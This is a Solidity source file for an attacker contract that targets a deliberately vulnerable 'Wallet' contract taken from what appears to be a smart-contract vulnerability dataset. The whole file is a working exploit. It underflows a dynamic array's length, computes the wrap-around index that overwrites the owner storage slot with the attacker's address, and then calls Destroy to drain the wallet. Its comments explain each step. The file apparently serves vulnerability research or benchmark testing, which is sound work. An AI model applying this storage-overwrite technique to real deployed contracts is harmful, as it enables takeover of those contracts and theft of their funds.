pragma solidity ^0.4.24;

import "../dataset/access_control/arbitrary_location_write_simple.sol";

contract ArbitraryWriteAttacker {
    Wallet public wallet;

    constructor(address _wallet) public {
        wallet = Wallet(_wallet);
    }

    function attack() public {
        // Underflow the array length so every storage slot becomes "in bounds".
        wallet.PopBonusCode();

        // Storage layout: slot 0 = bonusCodes (length), slot 1 = owner.
        // Dynamic array data starts at keccak256(slot). Find the index that
        // maps onto slot 1 (owner) via wrap-around arithmetic.
        uint dataStart = uint(keccak256(abi.encodePacked(uint256(0))));
        uint idx = uint(1) - dataStart; // dataStart + idx == 1 (mod 2^256)

        // Overwrite owner with this attacker contract's address.
        wallet.UpdateBonusCodeAt(idx, uint(address(this)));

        // Now we are the owner: drain the wallet to ourselves.
        wallet.Destroy();
    }

    function () public payable {}
}
